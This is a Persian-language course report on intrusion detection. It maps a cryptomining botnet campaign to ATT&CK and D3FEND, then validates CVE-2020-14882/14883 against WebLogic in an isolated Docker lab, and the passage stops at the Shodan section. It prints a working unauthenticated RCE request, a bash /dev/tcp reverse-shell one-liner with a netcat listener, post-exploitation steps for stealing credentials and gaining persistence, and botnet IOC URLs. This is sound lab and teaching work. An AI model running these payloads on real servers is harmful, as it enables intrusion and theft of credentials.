# گزارش تمرین اول — درس تشخیص نفوذ

## خلاصه اجرایی

این گزارش سه تمرین اصلی و یک تمرین امتیازی را پوشش می‌دهد. وضعیت اجرای هر بخش، صریح و بدون ادعای اضافی، به‌صورت زیر است:

| بخش | موضوع | وضعیت |
|---|---|---|
| تمرین ۱ | نگاشت کمپین TangerineTurkey به ATT&CK v20 و طراحی دفاع با D3FEND | **کامل و بر پایه‌ی شاهد صفحه‌به‌صفحه از گزارش CTI** |
| تمرین ۲ | اعتبارسنجی عملی CVE-2020-14882 (WebLogic) + طراحی سازوکار شناسایی | **کامل و اجراشده**: RCE و شل معکوس واقعی، تحلیل Shodan، قواعد تشخیص |
| تمرین ۳ | ساختارهای پردازش/ترد در ویندوز با WinDbg | **پروتکل اجرایی کامل**؛ اجرای عملی نیازمند دو ماشین ویندوز (در این محیط ممکن نبود) |
| تمرین امتیازی | فارنزیک حافظه‌ی Stuxnet با Volatility | **پروتکل کامل**؛ فایل دامپ در اختیار قرار نگرفته بود |

### یافته‌های کلیدی

1. **کمپین:** گزارش، یک بات‌نت ماژولار با انتشار از طریق رسانه‌های قابل حمل و SMB را مستند می‌کند؛ ۱۳ رفتار در ATT&CK v20 نگاشت شد (۱۰ رفتار با اطمینان بالا) و ۶ تاکتیک بدون شاهد صریح، به‌عنوان «شواهد ناکافی» ثبت شدند.
2. **آسیب‌پذیری:** زنجیره‌ی CVE-2020-14882 (دور زدن احراز هویت، CVSS 9.8) + CVE-2020-14883 (اجرای دستور) روی WebLogic 12.2.1.3 عملاً به اجرای کد بدون احراز هویت و شل معکوس با کاربر `oracle` انجامید.
3. **مواجهه‌ی اینترنتی:** جست‌وجوی Shodan نشان داد پورت پیش‌فرض کنسول WebLogic (7001) در اینترنت عمومی قابل مشاهده است (۴۴۱ نتیجه در کوئری `weblogic` و ۴۲ نتیجه در کوئری `Oracle WebLogic`) — یعنی سطح حمله‌ی این تمرین در دنیای واقعی هم باز است.
4. **نقص در کد تمرین:** برنامه‌ی `rev.c` داده‌شده فایل `process_info.txt` را نمی‌نویسد و هیچ `WriteFile`ای صدا نمی‌زند؛ نسخه‌ی اصلاح‌شده در پیوست تمرین ۳ ارائه شده است.
5. **درس اصلی:** شناسایی، پیش از پیشگیری هزینه دارد؛ در هر دو تمرین عملی، «یک لایه‌ی کنترلی در نقطه‌ی ورود» (فایل ورودی از رسانه، و دسترسی به پورت کنسول) بیشترین کاهش ریسک را با کمترین پیچیدگی می‌دهد.

### ساختار گزارش

- **تمرین ۱:** تحلیل کمپین، جدول ۱۳ ردیفه‌ی ATT&CK، بخش شواهد ناکافی، جدول ۹ ردیفه‌ی D3FEND.
- **تمرین ۲:** انتخاب و راستی‌آزمایی CVE در NVD، محیط ایزوله، اثرانگشت‌گیری، PoC، شل معکوس، سطح دسترسی، Shodan، طراحی شناسایی (WAF/Suricata/Sigma/auditd).
- **تمرین ۳:** راه‌اندازی kernel debugging، اصلاح `rev.c`، و پاسخ فنی شش پرسش (لیست پردازش، `_EPROCESS`، فضای آدرس، `Protection`، اولویت ترد، مسیر `WriteFile`).
- **تمرین امتیازی:** پروتکل Volatility و معیارهای تشخیص rootkit و PE.
- **پیوست:** محیط اجرا، انحراف‌ها، بازتولیدپذیری، فهرست مدارک، بیانیه‌ی اخلاقی.

> **بیانیه‌ی صداقت گزارش:** هر خروجی دستور در بخش‌های اجراشده، واقعی و آرشیو‌شده در `report/evidence/` است. در بخش‌هایی که امکان اجرا نبود، همه‌ی خروجی‌ها با برچسب «خروجی مورد انتظار» و به‌صورت شکل (نه مقدار واقعی) آمده‌اند و هیچ PID، آدرس حافظه یا نتیجه‌ای جعل نشده است.
# تمرین اول: تحلیل کمپین TangerineTurkey با MITRE ATT&CK و طراحی دفاع با D3FEND

<div class="statusbox">

**نسخه چارچوب‌ها:** MITRE ATT&CK **v20.0** (نسخه جاری، بازیابی‌شده در ۲۰۲۶-۱۱-۰۱ از `attack.mitre.org`) و MITRE D3FEND (فهرست رسمی تکنیک‌ها از `d3fend.mitre.org/ontologies/d3fend.csv`، همان تاریخ).
**منبع رفتاری:** `GRAPH_TR-CyberCriminal-TangerineTurkey-H_Report_FA.pdf` (۷۷ صفحه، نسخه فارسی، منتشرشده توسط تیم CTI شرکت گراف).
**قاعده شماره‌گذاری صفحه:** همه شماره‌صفحه‌های این گزارش، **شماره صفحه در فایل PDF** هستند (نه شماره‌ی چاپ‌شده‌ی سند داخلی) تا قابل بازبینی باشد.

</div>

## ۱. خلاصه‌ی چیزی که گزارش مستند می‌کند

گزارش، یک کمپین سایبری با انگیزه‌ی مالی را توصیف می‌کند که در آن از یک **بات‌نت ماژولار** برای انتشار payload استخراج ارز دیجیتال (XMR/Monero) استفاده شده است. سه ویژگی ساختاری که گزارش بر آن‌ها تأکید دارد:

1. انتشار از طریق **رسانه‌های قابل حمل و تبادل فایل** در شبکه‌های ایزوله (ص ۱۳ و ۱۶).
2. **انتشار درون‌سازمانی از طریق SMB** و حرکت جانبی (ص ۱۴ و ۱۷).
3. معماری **مبتنی بر پایگاه داده با دستوردهی مرکزی** — یعنی برخلاف ماینرهای آماده، زیرساختی با قابلیت تغییر مأموریت (ص ۱۷): «ساختار ارتباطی مبتنی بر پایگاه داده، مکانیزم‌های انتشار درون‌سازمانی از طریق SMB و قابلیت جمع‌آوری اطلاعات میزبان، بیانگر آن است که این زیرساخت صرفاً برای عملیات Mining طراحی نشده و ظرفیت تغییر یا توسعه مأموریت را داراست.»

**قید مهم درباره سطح شواهد:** این گزارش یک محصول CTI سطح‌بالا است، نه گزارش DFIR؛ بنابراین رفتارها در سطح «قابلیت مشاهده‌شده در نمونه» و «مکانیزم‌های شناسایی‌شده» مستند شده‌اند و شواهد تله‌متری خام (لاگ میزبان، PCAP، EDR) در آن ارائه نشده است. این نکته مبنای ستون «سطح اطمینان» در جدول بعدی است.

## ۲. نگاشت رفتارهای مهاجم به ATT&CK v20

<div class="statusbox">

**یادداشت نسخه:** در ATT&CK v20، تاکتیک TA0005 از «Defense Evasion» به **«Stealth»** تغییر نام داده است و زیرتکنیک `T1574.002` (DLL Side-Loading) از ماتریس حذف/ادغام شده و رفتار آن ذیل **`T1574.001` (Hijack Execution Flow: DLL)** ارجاع داده می‌شود. جدول زیر بر پایه‌ی نام‌گذاری v20 تنظیم شده است.

</div>

| # | صفحه | شاهد از گزارش | تاکتیک | تکنیک/زیرتکنیک (ID) | سطح اطمینان |
|---|---|---|---|---|---|
| ۱ | ۱۳، ۱۶ | «نمونه‌های اولیه این کمپین از طریق تبادل فایل و به‌ویژه رسانه‌های قابل حمل (مانند USB) شناسایی شده‌اند»؛ انتقال فایل با فلش/CD به شبکه‌های ایزوله | Initial Access | `T1091` Replication Through Removable Media | بالا |
| ۲ | ۲۹ | «`USB Drive.lnk` in USB Flash» → «Create a dir by flash name» → «Move flash files in new dir» | Execution | `T1204.002` Malicious File | بالا |
| ۳ | ۲۹ | `rootdir\x{random}.vbs` و `rootdir\x{random}.bat` (EXECUTE) | Execution | `T1059.005` Visual Basic (+ `T1059.003` Windows Command Shell) | بالا |
| ۴ | ۲۹، ۲۱ | «`COPY C:\Windows\System32\Printui.exe`» + «DLL Side Loading»؛ `printui.dll` جعلی در `System32` | Stealth | `T1574.001` Hijack Execution Flow: DLL | بالا |
| ۵ | ۲۰، ۲۱، ۲۹ | `C:\Windows\System32\usvcldr64.dat`، `C:\Windows\System32\winsvcf\x359849.dat`، `backup_f64.exe`، `crypti.exe` | Stealth | `T1036.005` Match Legitimate Resource Name or Location | بالا |
| ۶ | ۲۱، ۲۹ | جدول IOC: «`Services` → `X{random} Service`»؛ در نمودار: «Create Service / Start Service» و «Svchost service» | Persistence | `T1543.003` Create or Modify System Process: Windows Service | بالا |
| ۷ | ۲۱ | جدول IOC: «`Schtasks` → `console_zero`» | Persistence | `T1053.005` Scheduled Task/Job: Scheduled Task | بالا |
| ۸ | ۲۹، ۴۴ | «Power: `HiberbootEnable=0`» / `Manager\Power: HiberbootEnabled = 0` | Stealth | `T1112` Modify Registry | بالا |
| ۹ | ۱۴، ۱۷ | «انتشار درون‌سازمانی از طریق SMB»؛ «اعمال محدودیت در دسترسی‌های شبکه داخلی یکی از مؤثرترین اقدامات کاهشی محسوب می‌شود» | Lateral Movement | `T1210` Exploitation of Remote Services | متوسط |
| ۱۰ | ۱۹ | payload روی سرویس‌های عمومی میزبانی شده: `hxxps://github[.]com/unvdwl/dwl/raw/main/botuhard.dat`، `hxxps://raw[.]githubusercontent[.]com/rootunvbot/mydata/...`، `hxxp://unvdwl[.]com/un2/uhard.dat` | Command and Control | `T1105` Ingress Tool Transfer (+ `T1102` Web Service) | بالا |
| ۱۱ | ۱۴، ۱۹ | «شناسایی ارتباطات مکرر زمان‌بندی شده به مقاصد ناشناس می‌تواند به کشف رفتارهای Beaconing کمک کند» (ص ۱۴) + دامنه‌های C2 (`rootunvbot[.]com`، `unvbotx[.]com`، ص ۱۹) | Command and Control | `T1071.001` Application Layer Protocol: Web Protocols | متوسط |
| ۱۲ | ۱۰، ۲۱، ۵۳، ۵۹ | استخراج XMR با `xmrig`؛ باینری‌های `crypti.exe` و `backup_f64.exe` در `System32` | Impact | `T1496` Resource Hijacking | بالا |
| ۱۳ | ۱۰ | لیست سیاه پردازش‌ها (`black_process_table` / `black_process_cpu_table`) برای پرهیز از شناسایی توسط ابزارهای مانیتورینگ و هایپروایزر | Stealth | `T1497.001` Virtualization/Sandbox Evasion: System Checks | متوسط |

### توضیح سه ردیف نیازمند استدلال

- **ردیف ۹ (`T1210`):** گزارش از «قابلیت انتشار از طریق SMB» سخن می‌گوید، اما مشخص نمی‌کند که انتشار با بهره‌برداری از یک آسیب‌پذیری SMB انجام می‌شود (مثل EternalBlue) یا با اعتبارنامه‌ی معتبر روی shareهای باز. اگر شاهد پشتیبان پیدا شود که با اعتبارنامه کار می‌کند، تکنیک درست‌تر `T1021.002` (SMB/Windows Admin Shares) است. به همین دلیل اطمینان «متوسط» ثبت شده است.
- **ردیف ۱۱ (`T1071.001`):** «Beaconing» در گزارش به‌عنوان یک **قابلیت قابل شناسایی/پایش** ذکر شده، نه به‌عنوان یک مشاهده‌ی اندازه‌گیری‌شده؛ بنابراین نوع پروتکل لایه‌ی کاربرد (HTTP/HTTPS) از ماهیت دامنه‌ها و مسیر `raw.githubusercontent.com` استنتاج شده است.
- **ردیف ۱۳ (`T1497.001`):** وجود جداول «پروسه‌های سیاه» در نمونه، نشانه‌ی بررسی محیط (presence of analysis tools) پیش از اجرا است. این استنتاج از نام و کارکرد جدول‌ها در تحلیل نمونه (ص ۱۰) گرفته شده و در گزارش به‌صراحت به‌عنوان «Sandbox Evasion» برچسب نخورده است.

## ۳. تاکتیک‌هایی که شواهد کافی ندارند

طبق الزام تمرین، مراحل و تکنیک‌هایی که گزارش برای آن‌ها شاهد صریح ارائه نمی‌دهد، نگاشت نشدند:

| تاکتیک | وضعیت | دلیل و آنچه برای رفع خلأ لازم است |
|---|---|---|
| Reconnaissance | **شواهد ناکافی** | هیچ اشاره‌ای به شناسایی هدف، اسکن یا جمع‌آوری اطلاعات پیش از حمله وجود ندارد؛ محصول CTI از منظر «قابلیت نمونه» نوشته شده، نه از منظر kill-chain کامل. |
| Resource Development | **شواهد ناکافی** | زیرساخت C2 (دامنه‌ها، ریپازیتوری‌های GitHub) دیده می‌شود، اما فرایند خرید/ثبت دامنه، ساخت گواهی یا آماده‌سازی حساب‌ها مستند نشده است. |
| Credential Access | **شواهد ناکافی** | هیچ مدرکی از dump اعتبارنامه (LSASS، SAM) یا سرقت توکن ارائه نشده؛ انتشار SMB می‌تواند با اعتبارنامه‌های از پیش موجود باشد که منشأ آن‌ها گزارش نشده است. |
| Discovery | **شواهد ناکافی** | گزارش از «قابلیت جمع‌آوری اطلاعات میزبان» (ص ۱۷) به‌صورت کلی نام می‌برد، اما فهرست دستورها/APIهای شناسایی (مثل `systeminfo`, `net view`) ارائه نشده؛ بنابراین نگاشت به `T1082`/`T1018` توجیه‌پذیر نیست. |
| Collection | **شواهد ناکافی** | قابلیت جمع‌آوری ذکر شده اما هیچ نمونه‌ای از فایل/داده‌ی جمع‌آوری‌شده یا مسیر staging ارائه نشده است. |
| Exfiltration | **شواهد ناکافی** | هیچ کانال یا الگوی خروج داده مستند نیست؛ تمام ارتباطات گزارش‌شده به دانلود payload و دستورگیری مربوط است. |
| **Initial Access (سطح کمپین)** | **نسبتاً مستند، با یک خلأ** | بردار ورود (رسانه قابل حمل/USB) مستند است، اما «اولین قربانی» و زمان/مکان ورود اولیه در گزارش مشخص نیست؛ یعنی نگاشت در سطح **قابلیت** انجام شده، نه در سطح **رخداد**. |

## ۴. بخش دوم: طراحی راهکارهای دفاعی با D3FEND

روش: برای هر تکنیک، یک تکنیک دفاعی D3FEND انتخاب شده که **تعریف رسمی‌اش مستقیماً همان رفتار مهاجم را هدف می‌گیرد**؛ نگاشت، تحلیلی است و بر پایه‌ی متن تعریف در فهرست رسمی D3FEND انجام شده، نه نقل‌قول از یک نگاشت از پیش منتشرشده.

| تکنیک ATT&CK | تکنیک دفاعی D3FEND (شناسه) | دسته | نحوه پیاده‌سازی عملی در سازمان با زیرساخت حیاتی | چگونه کمک می‌کند |
|---|---|---|---|---|
| `T1091` رسانه قابل حمل | **D3-EFA** Emulated File Analysis | Detect | ایستگاه‌های کاری حساس: اجرای خودکار تحلیل شبیه‌سازی‌شده روی هر فایل ورودی از USB/دیسک (سندباکس داخلی مثل CAPE یا Defender Sandbox) پیش از باز شدن؛ ایستگاه‌های کیوسک انتقال فایل (ص ۱۶ گزارش) به‌عنوان تنها نقطه‌ی مجاز ورود فایل، با صف بررسی و تأیید. | جلوگیری از ورود: فایل تا تأیید نشدن اجرا نمی‌شود؛ شناسایی: اجرای مشکوک در محیط شبیه‌سازی ثبت و به SOC ارسال می‌شود. |
| `T1574.001` DLL Side-Loading | **D3-PCSV** Process Code Segment Verification (+ **D3-EAL** Executable Allowlisting) | Detect (و Isolate) | WDAC/AppLocker در حالت enforce روی `System32` و پوشه‌های برنامه‌ها؛ فقط DLLهای امضاشده‌ی مایکروسافت/ناشر مجاز بارگذاری شوند؛ EDR با قابلیت «حافظه‌ی کد در حال اجرا را با فایل روی دیسک مقایسه کن» برای `printui.exe` و میزبان‌های مشابه. | جلوگیری: DLL بدون امضا بارگذاری نمی‌شود؛ شناسایی: عدم تطابق کد حافظه با فایل دیسک = تزریق/سایدلود. |
| `T1543.003` سرویس ویندوز | **D3-SBV** Service Binary Verification | Detect | Sysmon (Event 13/7045) + باسلاین هش باینری همه‌ی سرویس‌ها؛ هشدار روی هر سرویس جدید یا تغییر مسیر باینری؛ کنترل ACL روی `HKLM\SYSTEM\CurrentControlSet\Services`؛ فهرست سفید نام سرویس‌های مجاز (جلوگیری از «`X{random} Service`»). | شناسایی فوری پایداری از طریق سرویس، که در این کمپین گام اصلی ماندگاری است؛ جلوگیری از ایجاد سرویس با نام تصادفی. |
| `T1036.005` جعل نام/مسیر | **D3-FIM** File Integrity Monitoring | Detect | FIM روی `C:\Windows\System32` و زیرپوشه‌ها با هش؛ هشدار روی ایجاد فایل `.dat`/`.exe` جدید در `System32` (مثل `winsvcf\`، `usvcldr64.dat`، `backup_f64.exe`)؛ تغذیه‌ی IOCهای ص ۲۰–۲۱ به لیست سیاه EDR. | شناسایی: مسیرهای قانونی اما محتوای جدید، دقیقاً همان الگویی است که این بدافزار استفاده می‌کند. |
| `T1059.005` VBScript | **D3-SEA** Script Execution Analysis | Detect | فعال‌سازی AMSI و logging اسکریپت (PowerShell/WScript) با ارسال به SIEM؛ ASR rule «Block execution of potentially obfuscated scripts» و «Block Office applications from creating child processes»؛ محدودسازی اجرای `wscript.exe`/`cscript.exe` برای کاربران غیرفنی. | جلوگیری: اجرای VBS از پوشه‌ی فلش مسدود می‌شود؛ شناسایی: محتوای اسکریپت رمزگشایی و ثبت می‌شود. |
| `T1210` انتشار SMB | **D3-NTF** Network Traffic Filtering | Isolate | میکرو‌سگمنتیشن: مسدودسازی SMB (445/139) بین ایستگاه‌های کاری و بین VLANها؛ فقط سرورهای فایل مجاز اجازه‌ی SMB دارند؛ در شبکه‌ی OT، هیچ SMB بین segmentها مجاز نیست. | کاهش اثر: انتشار کرم‌گونه متوقف می‌شود؛ حتی با آلودگی یک میزبان، دامنه‌ی نفوذ محدود می‌ماند. |
| `T1105` / `T1071.001` دانلود payload و C2 وب | **D3-DNSTA** DNS Traffic Analysis (+ **D3-NTSA** Network Traffic Signature Analysis) | Detect | لاگ DNS با بازه‌ی نگهداری کافی + تحلیل beaconing (فاصله‌ی منظم، اندازه‌ی ثابت)؛ پراکسی خروجی با TLS inspection برای فهرست سفید دامنه؛ فید IOCهای `unvdwl[.]com`، `rootunvbot[.]com`، `unvbotx[.]com` به DNS sinkhole. | شناسایی: الگوی beaconing و دامنه‌های تازه‌ثبت‌شده؛ جلوگیری: دسترسی به دامنه‌های IOC در DNS مسدود می‌شود. |
| `T1496` استخراج رمزارز | **D3-PSA** Process Spawn Analysis | Detect | قاعده‌ی EDR روی خط فرمان و ویژگی‌های پردازش (استخراج pool/URL، مصرف پایدار CPU، سرویس با نام تصادفی که فرزند `svchost` است)؛ هشدار مصرف CPU/GPU در SIEM به‌صورت همبسته با ایجاد سرویس جدید. | شناسایی: ماینر حتی وقتی پردازش‌های مانیتورینگ را «لیست سیاه» می‌کند، در سطح مصرف منابع و ایجاد سرویس ردی می‌گذارد. |
| `T1112` تغییر رجیستری | **D3-RKD** Registry Key Deletion | Evict | Audit روی کلیدهای قدرت (`HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Power`)؛ پس از شناسایی، مقدار `HiberbootEnabled` به وضعیت پایه برگردانده شود و تغییر به‌عنوان IOC ثبت گردد. | کاهش اثر: خاموش‌شدن Fast Startup که برای پایداری پس از ریست استفاده می‌شود، بی‌اثر می‌شود؛ تغییر غیرمجاز هم شناسایی می‌گردد. |

### چرا این انتخاب‌ها برای زیرساخت حیاتی مناسب‌اند

- **کمترین اتکا به عامل انسانی:** سه کنترل اول (تحلیل فایل، allowlisting، تأیید باینری سرویس) خودکار هستند و در محیط‌هایی که اپراتور دسترسی ادمین محدود دارد، قابل اجرا هستند.
- **هم‌راستا با بردار واقعی کمپین:** چون بردار ورود «فایل از رسانه» است (ص ۱۳)، کنترل نقطه‌ی ورود فایل (D3-EFA) بیشترین اثر را با کمترین هزینه دارد — همان نتیجه‌گیری گزارش در ص ۱۳ که «یک لایه کنترلی در نقطه ورود فایل، قادر است زنجیره حمله را در همان مرحله ابتدایی متوقف کند».
- **قابل سنجش:** هر مورد یک تله‌متری مشخص (هش باینری سرویس، DNS log، رویداد FIM) تولید می‌کند که می‌توان نرخ تشخیص و زمان پاسخ را برای آن اندازه گرفت — شرط لازم برای گزارش‌دهی به مدیریت در محیط حیاتی.

## ۵. محدودیت‌ها

1. نگاشت بر پایه‌ی **قابلیت‌های توصیف‌شده در گزارش** است، نه شواهد رخداد؛ بنابراین برای استفاده در تشخیص، هر ردیف باید با تله‌متری محیط هدف (Sysmon/EDR/DNS) اعتبارسنجی شود.
2. گزارش، تاکتیک‌های پیش از نفوذ و پس از استخراج (Recon تا Exfiltration) را پوشش نمی‌دهد؛ نبود آن‌ها در جدول به‌معنای نبود آن رفتارها در کمپین واقعی نیست.
3. سه تکنیک «متوسط اطمینان» نیازمند تأیید با نمونه/تحلیل ثانویه هستند؛ در گزارش نهایی به‌عنوان «نگاشت با اطمینان متوسط» علامت‌گذاری شده‌اند.
4. نسخه‌بندی ATT&CK متغیر است: زیرتکنیک‌های حذف‌شده (مثل `T1574.002`) در گزارش‌های قدیمی‌تر رایج‌اند و مقایسه‌ی بین‌سندی باید با ذکر نسخه انجام شود.

## ۶. منابع

- GRAPH CTI, *تحلیل زیرساخت و زنجیره حمله یک Botnet ژورئر و Payload استخراج Miner* (نسخه فارسی)، ۱۴۰۳ — فایل `GRAPH_TR-CyberCriminal-TangerineTurkey-H_Report_FA.pdf`.
- MITRE ATT&CK v20.0 — `https://attack.mitre.org` (بازیابی: ۲۰۲۶-۱۱-۰۱).
- MITRE D3FEND — فهرست رسمی تکنیک‌ها، `https://d3fend.mitre.org/ontologies/d3fend.csv` و صفحات `https://d3fend.mitre.org/technique/d3f:<ClassName>` (بازیابی: ۲۰۲۶-۱۱-۰۱).
# تمرین دوم: اعتبارسنجی یک آسیب‌پذیری بحرانی و طراحی سازوکار شناسایی آن

<div class="statusbox">

**وضعیت اجرا:** این بخش به‌صورت عملی اجرا و اعتبارسنجی شد (تاریخ اجرا: ۲۰۲۶-۱۱-۰۱). تنها انحراف از صورت تمرین در *نوع* ماشین‌ها است: به‌جای دو ماشین مجازی، دو **container** روی یک شبکه‌ی Docker از نوع `--internal` (بدون مسیر به اینترنت) استفاده شد؛ دلیل و سنجش ایزوله‌بودن در بخش ۲ آمده است. تمام خروجی‌های گزارش، خروجی واقعی اجرا هستند و در `report/evidence/` آرشیو شده‌اند.

</div>

## ۱. انتخاب آسیب‌پذیری و راستی‌آزمایی در NVD

**CVE-2020-14882 — Oracle WebLogic Server، مؤلفه‌ی Console**

| مورد | مقدار (منبع: `services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2020-14882`) |
|---|---|
| تاریخ انتشار NVD | ۲۰۲۰-۱۰-۲۱ |
| وضعیت تحلیل | Analyzed |
| CVSS v3.1 (Oracle) | **۹.۸ — CRITICAL** |
| بردار CVSS v3.1 | `AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CVSS v2 (NVD) | ۱۰.۰ (`AV:N/AC:L/Au:N/C:C/I:C/A:C`) |
| نسخه‌های آسیب‌دیده | 10.3.6.0.0، 12.1.3.0.0، **12.2.1.3.0**، 12.2.1.4.0، 14.1.1.0.0 |
| توضیح NVD | «Vulnerability in the Oracle WebLogic Server product … (component: Console)» |

شرط «CVSS ≥ ۹.۰ و امکان RCE» برآورده می‌شود. نکته‌ی فنی مهم که در گزارش صریح ثبت می‌شود: زنجیره‌ی اکسپلویت از **دو** CVE تشکیل شده است:

- **CVE-2020-14882** (۹.۸): دور زدن احراز هویت کنسول مدیریت با path traversal در `/console/css/` (بدون نیاز به اعتبارنامه، از راه دور).
- **CVE-2020-14883** (۷.۲ در CVSS v3.1، `PR:H`): اجرای دستور با `com.tangosol.coherence.mvel2.sh.ShellSession` یا `FileSystemXmlApplicationContext` در کنسول.

ترکیب این دو، اجرای کد از راه دور **بدون احراز هویت** را ممکن می‌کند؛ به همین دلیل Vulhub این سناریو را زیر نام `weblogic/CVE-2020-14882` منتشر کرده است. در گزارش، امتیاز ۹.۸ به CVE اول نسبت داده می‌شود و نقش CVE دوم به‌عنوان «حلقه‌ی دوم زنجیره» مستند می‌گردد — نه به‌عنوان یک آسیب‌پذیری مستقل بحرانی.

## ۲. محیط آزمایش

| نقش | پیاده‌سازی | آدرس در شبکه‌ی ایزوله |
|---|---|---|
| ماشین آزمایش (هدف) | container از ایمیج `vulhub/weblogic:12.2.1.3-2018` (Oracle Linux 7.4، WebLogic 12.2.1.3) | `10.66.0.2` |
| ماشین تحلیل (مهاجم) | container از `alpine:3.20` + `nmap`, `netcat-openbsd`, `curl`, `bash`, `tcpdump` | `10.66.0.3` |
| شبکه | Docker network `hw1-isolated` با `--internal` و `--subnet 10.66.0.0/24` | — |

ایزوله بودن شبکه به‌صورت تجربی سنجیده شد: از داخل ماشین هدف، هر تلاش برای رسیدن به اینترنت شکست می‌خورد:

```text
$ docker exec hw1-target curl -s -m 4 -o /dev/null -w "%{http_code}\n" https://github.com
000        # بدون مسیر خروج؛ معادل «no-internet»
```

انحراف مستند: ماشین تحلیل موقتاً به شبکه‌ی `bridge` هم متصل بود تا بسته‌های `nmap`/`netcat` نصب شوند (معادل یک Kali با ابزارهای از پیش نصب‌شده). پس از نصب، تنها مسیر مورد استفاده برای حمله، شبکه‌ی `hw1-isolated` بود. هیچ پورت هدفی روی هاست منتشر نشد (بدون `-p 7001:7001`)، بنابراین سرویس از بیرون شبکه در دسترس نیست.

## ۳. راه‌اندازی و اثرانگشت‌گیری سرویس

راه‌اندازی مطابق سناریوی Vulhub:

```bash
git clone https://github.com/vulhub/vulhub
cd vulhub/weblogic/CVE-2020-14882
docker compose up -d     # در این اجرا: docker run معادل همان compose
docker logs --tail 5 hw1-target
# <Notice> <JMX> <BEA-149512> <JMX Connector Server started at service:jmx:iiop://10.66.0.2:7001/...>
```

اثرانگشت‌گیری از ماشین تحلیل (`report/evidence/ex2-nmap.txt`):

```text
$ nmap -Pn -sV -p7001 -T4 10.66.0.2
PORT     STATE SERVICE VERSION
7001/tcp open  http    Oracle WebLogic admin httpd 12.2.1.3 (T3 enabled)
```

هدرهای HTTP (`report/evidence/ex2-headers.txt`) و صفحه‌ی ورود کنسول:

```text
$ curl -i http://10.66.0.2:7001/console/login/LoginForm.jsp
HTTP/1.1 200 OK
Set-Cookie: ADMINCONSOLESESSION=...; path=/console/; HttpOnly
Content-Type: text/html; charset=UTF-8
```

**شواهد تطبیق:** نسخه‌ی شناسایی‌شده `12.2.1.3` دقیقاً یکی از نسخه‌های آسیب‌دیده‌ی فهرست NVD است؛ پورت `7001` پورت پیش‌فرض کنسول مدیریت WebLogic و کوکی `ADMINCONSOLESESSION` نشانه‌ی همان مؤلفه‌ی آسیب‌پذیر (Console) است. جمع این سه شاهد (نسخه + پورت + نشانگر مؤلفه) تطبیق سرویس با CVE را محرز می‌کند؛ در محیط واقعی، نسخه‌ی banner تنها یک «حدس» است و باید با درخواست نسخه‌ی دقیق patch تأیید شود.

## ۴. PoC، منطق عملکرد و پیش‌نیازها

**منبع:** سناریوی رسمی Vulhub (`vulhub/weblogic/CVE-2020-14882`)، مشاوره‌ی Oracle CPU اکتبر ۲۰۲۰، و تحلیل عمومی منتشرشده‌ی Chaitin (تحقیق @Voidfyoo) که Vulhub به آن ارجاع می‌دهد.

**منطق عملکرد در سه گام:**

1. مسیر `/console/css/` با ساختار static file سرو می‌شود و کنترل دسترسی کنسول روی آن اعمال نمی‌شود.
2. با دوبار کدگذاری‌کردنِ `..` (`%252e%252e%252f` که پس از یک بار decode به `%2e%2e%2f` و سپس به `../` تبدیل می‌شود) مسیر به `/console/console.portal` می‌رسد؛ کنسول آن را «درخواست معتبر» می‌بیند و احراز هویت دور زده می‌شود (**CVE-2020-14882**).
3. پارامتر `handle` به `MBean` کنترل‌شده‌ی `com.tangosol.coherence.mvel2.sh.ShellSession` می‌رسد که عبارت MVEL را ارزیابی می‌کند؛ در نتیجه `java.lang.Runtime.getRuntime().exec(...)` اجرا می‌شود (**CVE-2020-14883**).

**پیش‌نیازها:** دسترسی HTTP به پورت کنسول (پیش‌فرض 7001)؛ نسخه‌ی آسیب‌دیده؛ عدم نیاز به اعتبارنامه؛ عدم نیاز به تعامل کاربر. **اثرات احتمالی:** اجرای کد با کاربر سرویس، خواندن/تغییر فایل‌های دامنه، استقرار برنامه‌ی مخرب (webshell پایدار)، دسترسی به اعتبارنامه‌های ذخیره‌شده و در نهایت حرکت جانبی به سمت پایگاه‌داده‌های پشت سرور.

## ۵. اجرا و اعتبارسنجی بهره‌برداری

### ۵.۱ اثبات اجرای کد

```bash
$ curl -s -o /dev/null -w 'rce_status=%{http_code}\n' \
  'http://10.66.0.2:7001/console/css/%252e%252e%252fconsole.portal?_nfpb=true&_pageLabel=&handle=com.tangosol.coherence.mvel2.sh.ShellSession(%22java.lang.Runtime.getRuntime().exec(%27touch%20/tmp/proof-14882%27);%22)'
rce_status=200

$ docker exec hw1-target ls -l /tmp/proof-14882
-rw-r----- 1 oracle oracle 0 Nov  1 16:08 /tmp/proof-14882
```

فایل با مالک `oracle` ساخته شد؛ یعنی کد در بستر پردازش WebLogic اجرا شده است، نه با کاربر دیگری.

### ۵.۲ شل معکوس (Reverse Shell)

```bash
# ماشین تحلیل: شنود
mkfifo /tmp/f; (cat /tmp/f | nc -l -p 4444 > /tmp/shell.log) &
# دستور داخل payload:  bash -i >& /dev/tcp/10.66.0.3/4444 0>&1
# هدف: درخواست HTTP بالا با handle=com.tangosol.coherence.mvel2.sh.ShellSession(...)
```

ترانسکریپت واقعی شل (`report/evidence/ex2-reverse-shell.txt`):

```text
[oracle@weblogic-target base_domain]$ id
uid=1000(oracle) gid=1000(oracle) groups=1000(oracle)
[oracle@weblogic-target base_domain]$ whoami
oracle
[oracle@weblogic-target base_domain]$ uname -a
Linux weblogic-target 7.2.8-9-omarchy ... x86_64 GNU/Linux
```

### ۵.۳ تحلیل سطح دسترسی به‌دست‌آمده

| پرسش | یافته |
|---|---|
| کاربر اجرا | `oracle` (uid 1000) — کاربر سرویس، **نه root** |
| سیستم‌عامل هدف | Oracle Linux Server 7.4 |
| دسترسی مستقیم به shell | دارد — تعاملی و بدون محدودیت (بدون `rbash`/`noexec`) |
| مسیر ارتقا | خواندن `base_domain/servers/AdminServer/security/boot.properties` (اعتبارنامه‌ی ادمین WebLogic)، استقرار WAR در `autodeploy` برای دسترسی پایدار، و استفاده از تنظیمات JDBC برای رسیدن به بانک اطلاعاتی داخلی |
| محدودیت | ارتقا به root در این سناریو بررسی نشد (خارج از دامنه‌ی تمرین) — دسترسی فعلی برای «کنترل کامل سرویس و اعتبارنامه‌های آن» کافی است |

**جمع‌بندی اعتبارسنجی:** آسیب‌پذیری واقعی، قابل بهره‌برداری از راه دور و بدون احراز هویت است؛ اجرای کد و شل معکوس عملاً تأیید شد.

## ۶. تحلیل مواجهه با Shodan

### ۶.۱ روش

